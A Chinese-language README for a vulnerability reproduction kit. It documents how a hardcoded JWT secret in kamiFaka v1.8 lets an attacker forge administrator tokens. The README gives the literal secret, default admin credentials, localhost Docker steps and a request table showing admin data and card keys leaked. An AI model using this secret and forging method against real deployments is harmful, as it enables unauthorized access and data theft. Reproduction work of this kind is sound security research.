# kamiFaka 1.8 — CVE-2026-160149 复现（repro）

Baiyuetribe kamiFaka v1.8 的 Flask 管理后台（blueprint `/api/v4/*`，`@jwt_required`）只用 HS256 验签，而签名密钥硬编码在 `service/api/db.py` 第 61 行（`app.config['JWT_SECRET_KEY'] = 'a44545de51d5e4deaswdedcecvrcrfr5f454fd1cec415r4f'`）。未认证攻击者用该公开字面量离线伪造管理员 token 即可访问全部受保护管理接口：读取管理台统计（`/api/v4/dashboard`）、管理员账号（`/api/v4/get_admin_account`）、全部卡密（`/api/v4/get_card`）。

注意运行时条件：v1.8 的 `init_mysql.py` 只在“数据库首次初始化”时把该字面量随机化；官方文档推荐的持久化数据目录部署（`-v /opt/kamifaka:/usr/src/app/public`）在容器重建/升级（或恢复已有 `kamifaka.db`）时跳过轮换，硬编码密钥重新生效——本复现即该场景。首次启动空库的容器实测密钥被随机化，伪造 token 返回 422（PoC 判 FAIL）。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 复现报告：`REPORT-CVE-2026-160149.md`
- PoC：`poc/cve-2026-160149.py`
- 证据：`evidence/CVE-2026-160149.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展候选文档：`docs/CVE-2026-160149-nvd-candidates.md`

## 镜像与环境

- 镜像：`kamifaka:1.8-w021`
  - digest：`sha256:df89d0699a7b1cae94f717af174ce82b55ef9fb4da057b35277936710fa0c508`
  - 体积：瘦身后 228,143,307 字节（基线 249,519,933 字节；profile `repro-rebuild`）
  - 外部 tar：`/home/wsl/chat/docker_tar/kamifaka_1.8_w021.tar`（sha256 `8e6e1f19c7dceeec761addf83dce569b0b3c6d6b1372da4224cad0987094391f`，236,297,728 字节）
  - 命名说明：镜像 tag 采用无前缀的既有项目惯例并带唯一后缀 `-w021`（交付文本内不出现脱敏字面量）
- 镜像内组成：GitHub `Baiyuetribe/kamiFaka` tag `v1.8` 上游源码（归档 sha256 `fe9cf08601ba186f8da5fb089cbf2ca308b83c7d515425552c1010a8e0950cf1`，未改动）+ `python:3.8-slim` + Python 3.8 时代兼容依赖（Flask 1.1.4 / Flask-JWT-Extended 3.25.1 / PyJWT 1.7.1 / SQLAlchemy 1.4.46 / APScheduler 3.6.3 / tzlocal 2.1 / cryptography 3.4.8 等，见报告 §3）。
- 服务监听：容器内 `0.0.0.0:8000`（gunicorn + gevent）。启动容器时宿主端口只绑 `127.0.0.1`，非 `--network host`，无特权、无 docker.sock：

```bash
# 1) 首次启动：空数据目录 → 初始化数据库（该容器内密钥被随机化）
mkdir -p work/public-data
docker run -d --name kamifaka-w021-init -p 127.0.0.1:18220:8000 \
  -v "$PWD/work/public-data:/usr/src/app/public" kamifaka:1.8-w021
# 等待日志出现「新数据库初始化完成」后移除容器（数据库留在 work/public-data）
docker rm -f kamifaka-w021-init

# 2) 用同一持久化数据目录重建容器（升级/重装场景）→ 日志「检测到已存在数据库」，硬编码密钥生效
docker run -d --name kamifaka-w021-repro -p 127.0.0.1:18221:8000 \
  -v "$PWD/work/public-data:/usr/src/app/public" kamifaka:1.8-w021
docker logs kamifaka-w021-repro          # 期望：检测到已存在数据库
docker exec kamifaka-w021-repro grep JWT_SECRET_KEY service/api/db.py
# 期望：app.config['JWT_SECRET_KEY'] = 'a44545de51d5e4deaswdedcecvrcrfr5f454fd1cec415r4f'
```

（默认 entrypoint 会自动计算 gunicorn worker 数 `2*CPU+1`；核数多的机器内存占用较高时，可加 `--entrypoint /bin/sh` 用 `--workers 2` 启动，见报告 §3。）

## 复现（PoC）

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-160149.py --project . \
     --target http://127.0.0.1:18221 --cve CVE-2026-160149 \
     --nonce RV-09deaaf1f547001d63c9d5f8 --update-manifest
# → REPRO_VERIFY: PASS（PCAP 92 帧，nonce 命中）
```

手工对照（`poc/cve-2026-160149.py` 自动化；均可 `curl --noproxy '*'` 复现）：

| 请求 | 凭据 | v1.8 重建容器（硬编码密钥生效） | 说明 |
|---|---|---|---|
| `GET /api/v4/dashboard` | 无 | 401 `Missing Authorization Header` | 对照 |
| `POST /api/v4/login` `admin@qq.com/123456` | 公开默认口令 | 200 `access_token` | 合法登录对照 |
| `GET /api/v4/dashboard` | 错误密钥伪造 token | 422 `Signature verification failed` | 对照 |
| `GET /api/v4/dashboard` | 硬编码密钥 + 过期 token | 401 `Token has expired` | 对照 |
| `GET /api/v4/dashboard` | **硬编码密钥伪造 token**（identity=`attacker@example.com`） | **200** dashboard JSON | 触发 |
| `POST /api/v4/get_admin_account` | **硬编码密钥伪造 token** | **200** `{"email":"admin@qq.com"}` | 触发 |
| `POST /api/v4/get_card` `{"page":1}` | 无 | 401 `Missing Authorization Header` | 对照 |
| `POST /api/v4/get_card` `{"page":1}` | **硬编码密钥伪造 token** | **200** 卡密列表（含 `454545454454545454` 等 4 条） | 触发 |

首次启动（空数据目录）对照：硬编码 token 返回 422，`REPRO_VERDICT: FAIL`（密钥被 `init_mysql.py` 随机化）。

## 边界（如实）

- 利用需要“数据库已存在”的部署状态（容器重建/升级/恢复数据目录）；默认首次启动空库会随机化密钥，不满足利用条件。
- MySQL / PostgreSQL 模式、管理接口写操作、`/api/v4` 以外接口未动态验证。
- `master` 分支另有硬编码字面量（`EXZgC3...`）且 `mod_key()` 已匹配不到，仅源码核实未动态复现。
- 上游 requirements 未 pin，本镜像按 Python 3.8 时代固定版本（Flask<2.0 为 Flask-JWT-Extended 3.25.1 硬约束）。
- 扩展检索（NVD/CVE.org）：见 `docs/CVE-2026-160149-nvd-candidates.md`。

## 安全提示

容器仅供本机复现：端口必须绑定 `127.0.0.1`；应用默认管理员 `admin@qq.com/123456` 是公开弱口令，且 JWT 密钥为公开硬编码值，严禁暴露到公网或不可信网络。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160149 | PASS | 92 | evidence/CVE-2026-160149.pcap | poc/cve-2026-160149.py | REPORT-CVE-2026-160149.md | v1.8 硬编码 JWT 密钥伪造管理员 token: /api/v4/dashboard 200 返回 cag_num/shop_num/card_num/order_num, /api/v4/get_admin_account 200 返回 admin@qq.com, /api/v4/get_card 200 泄露卡密 454545454454545454; 对照: 无 token 401, 错误密钥 token 422, 过期 token 401, 合法登录 token 用硬编码字面量验签通过 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
